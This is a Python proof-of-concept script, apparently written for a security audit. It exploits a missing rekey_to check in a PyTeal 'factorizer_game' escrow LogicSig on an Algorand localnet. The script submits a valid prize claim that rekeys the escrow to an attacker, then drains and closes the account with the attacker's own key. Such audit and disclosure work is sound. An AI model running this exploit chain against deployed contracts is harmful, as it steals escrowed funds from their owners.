#!/usr/bin/env python3
"""
F2 — examples/signature/factorizer_game.py : missing `rekey_to == zero` guard.

Every other signature example in the repo asserts
`Txn.rekey_to() == Global.zero_address()`; factorizer_game does not. An attacker who
knows the public roots submits a VALID prize claim with `RekeyTo = attacker`. The
LogicSig approves it, the escrow's AuthAddr is reassigned to the attacker, and the
attacker then drains the ENTIRE remaining balance with an ordinary signature —
no LogicSig required. The contract is permanently taken over.

End-to-end: normal flow (honest claim) -> exploit (rekey) -> final impact (full
drain + account close) -> negative control (further LogicSig claims now fail).
Environment: localnet. Imports the verbatim example; escrow address derived via
algod.compile (repo convention, cf. tests/integration signature() helper).
"""
import base64, importlib.util, inspect, json, os
from pathlib import Path

from algosdk import account, mnemonic, transaction, kmd, logic
from algosdk.v2client import algod
from algosdk.error import AlgodHTTPError
from pyteal import compileTeal, Mode

ALGOD_URL   = os.environ.get("ALGOD_URL", "http://localhost:4001")
ALGOD_TOKEN = os.environ.get("ALGOD_TOKEN", "a" * 64)
KMD_URL     = os.environ.get("KMD_URL", "http://localhost:4002")
KMD_TOKEN   = os.environ.get("KMD_TOKEN", "a" * 64)
PYTEAL_REPO = Path(os.environ.get("PYTEAL_REPO", ".")).resolve()
TEAL_VERSION = 6
A, B, C, PRIZE = 1, 12, 35, 10_000_000      # roots 5 & 7 ; perfect-fit prize = 10 ALGO
ROOTS = [(5).to_bytes(8, "big"), (7).to_bytes(8, "big")]
ART = Path(__file__).parent
client = algod.AlgodClient(ALGOD_TOKEN, ALGOD_URL)

# ----- build the LogicSig from the AUDITED example verbatim --------------------
spec = importlib.util.spec_from_file_location(
    "factorizer_game", PYTEAL_REPO / "examples/signature/factorizer_game.py")
mod = importlib.util.module_from_spec(spec); spec.loader.exec_module(mod)
builder = getattr(mod, "factorizer_game")
nparams = len(inspect.signature(builder).parameters)
if   nparams == 3: expr = builder(A, B, C)
elif nparams == 4: expr = builder(A, B, C, PRIZE)
else:              expr = builder()                     # Tmpl-based variant
teal = compileTeal(expr, mode=Mode.Signature, version=TEAL_VERSION, assemble_constants=True)
for k, v in {"TMPL_A": A, "TMPL_B": B, "TMPL_C": C, "TMPL_PRIZE": PRIZE}.items():
    teal = teal.replace(k, str(v))

# Static proof of the missing guard (independent of runtime):
assert "rekey_to" not in teal, "expected NO rekey_to guard in factorizer_game"
print("static check: compiled program contains NO rekey_to guard  [VULN CONFIRMED]")

comp = client.compile(teal)
ESCROW = comp["hash"]                                    # repo convention: compile->hash
PROGRAM = base64.b64decode(comp["result"])
(ART / "factorizer.teal").write_text(teal)

# ----- helpers -----------------------------------------------------------------
def funder():
    mn = os.environ.get("FUNDED_MNEMONIC")
    if mn:
        sk = mnemonic.to_private_key(mn); return account.address_from_private_key(sk), sk
    k = kmd.KMDClient(KMD_TOKEN, KMD_URL)
    wid = next(w["id"] for w in k.list_wallets() if w["name"] == "unencrypted-default-wallet")
    wh = k.init_wallet_handle(wid, ""); addr = k.list_keys(wh)[0]
    return addr, k.export_key(wh, "", addr)

def sp():
    p = client.suggested_params(); p.fee = 1000; p.flat_fee = True; return p

def send(txn, sk):
    return transaction.wait_for_confirmation(client, client.send_transaction(txn.sign(sk)), 10)

def send_lsig(txn, lsig):
    stxn = transaction.LogicSigTransaction(txn, lsig)
    return transaction.wait_for_confirmation(client, client.send_raw_transaction(stxn), 10)

def bal(addr):
    try: return client.account_info(addr)["amount"]
    except AlgodHTTPError: return 0

def auth(addr):
    return client.account_info(addr).get("auth-addr")

def dump(name, obj): (ART / name).write_text(json.dumps(obj, indent=2, default=str))

FUNDER, FUNDER_SK = funder()
ATTACKER, ATTACKER_SK = account.generate_account()
SOLVER, SOLVER_SK     = account.generate_account()
send(transaction.PaymentTxn(FUNDER, sp(), ATTACKER, 5_000_000, note=b"poc"), FUNDER_SK)
send(transaction.PaymentTxn(FUNDER, sp(), SOLVER,   5_000_000, note=b"poc"), FUNDER_SK)

# ===============================================================================
print("=" * 72); print("SETUP — fund the game escrow with 100 ALGO")
print("=" * 72)
send(transaction.PaymentTxn(FUNDER, sp(), ESCROW, 100_000_000, note=b"fund"), FUNDER_SK)
before = {"escrow_balance": bal(ESCROW), "escrow_auth_addr": auth(ESCROW)}
dump("before.json", before)
print(f"BEFORE: escrow={ESCROW}\n        balance={before['escrow_balance']/1e6} ALGO  auth-addr={before['escrow_auth_addr']}")
assert before["escrow_balance"] == 100_000_000 and before["escrow_auth_addr"] is None

# ===============================================================================
print("\n" + "=" * 72); print("NORMAL FLOW — an honest solver claims the prize")
print("=" * 72)
lsig = transaction.LogicSig(PROGRAM, args=ROOTS)
claim = transaction.PaymentTxn(ESCROW, sp(), SOLVER, PRIZE, note=b"claim")
send_lsig(claim, lsig)
print(f"honest claim paid {PRIZE/1e6} ALGO; escrow now {bal(ESCROW)/1e6} ALGO")
assert bal(SOLVER) >= 5_000_000 + PRIZE - 1000
print("PASS: game works as designed for a legitimate claim.\n")

# ===============================================================================
print("=" * 72); print("EXPLOIT — valid claim + RekeyTo=attacker (1 transaction)")
print("=" * 72)
bal_before_exploit = bal(ESCROW)
evil = transaction.PaymentTxn(ESCROW, sp(), ATTACKER, PRIZE, note=b"evil",
                              rekey_to=ATTACKER)          # <-- the unguarded field
send_lsig(evil, transaction.LogicSig(PROGRAM, args=ROOTS))
after_rekey = {"escrow_balance": bal(ESCROW), "escrow_auth_addr": auth(ESCROW)}
dump("after_rekey.json", after_rekey)
print(f"AFTER-1: escrow auth-addr = {after_rekey['escrow_auth_addr']}")
assert after_rekey["escrow_auth_addr"] == ATTACKER
print("PASS: escrow signing authority transferred to the attacker.\n")

# ===============================================================================
print("=" * 72); print("FINAL IMPACT — drain everything with an ORDINARY signature")
print("=" * 72)
drain = transaction.PaymentTxn(ESCROW, sp(), ATTACKER, 0, note=b"drain",
                               close_remainder_to=ATTACKER)
send(drain, ATTACKER_SK)                                  # attacker's own key, no LogicSig
attacker_gain = bal(ATTACKER)
after = {"escrow_balance": bal(ESCROW), "escrow_auth_addr": auth(ESCROW),
         "attacker_balance": attacker_gain}
dump("after.json", after)
print(f"AFTER-2: escrow balance = {after['escrow_balance']}  (account closed)")
print(f"         attacker holds {attacker_gain/1e6} ALGO")
assert after["escrow_balance"] == 0
assert attacker_gain >= bal_before_exploit - 2000        # captured ~all remaining funds
print("PASS: entire escrow drained; contract permanently taken over.\n")

# ===============================================================================
print("=" * 72); print("NEGATIVE CONTROL — further LogicSig claims now fail")
print("=" * 72)
try:
    send_lsig(transaction.PaymentTxn(ESCROW, sp(), ATTACKER, PRIZE, note=b"again"),
              transaction.LogicSig(PROGRAM, args=ROOTS))
    raise AssertionError("expected auth-mismatch rejection")
except AlgodHTTPError as e:
    print(f"further lsig claim rejected as expected: {str(e)[:120]}")
print("\nALL F2 CHECKS PASSED.")
